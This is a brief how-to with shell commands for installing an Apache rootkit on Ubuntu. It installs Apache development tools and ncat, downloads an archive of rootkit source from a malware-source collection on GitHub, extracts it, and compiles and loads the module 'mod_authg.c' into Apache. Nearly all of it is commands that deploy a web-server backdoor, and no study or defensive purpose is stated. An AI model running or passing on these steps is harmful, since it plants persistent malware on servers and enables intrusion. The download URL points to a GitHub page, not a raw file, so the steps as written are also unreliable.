# Installing Apache RootKit on Ubuntu: 

On my Xubuntu machine in the terminal emulator I need to run the following commands:

```
sudo apt update && sudo apt install apache2 apache2-dev apache2-utils ncat
cd /tmp

wget -c https://github.com/vxunderground/MalwareSourceCode/blob/main/Linux/Rootkits/Rootkit.Linux.Apache-rootkit.7z

7z e Rootkit.Linux.Apache-rootkit.7z

sudo apxs -c -i mod_authg.c
```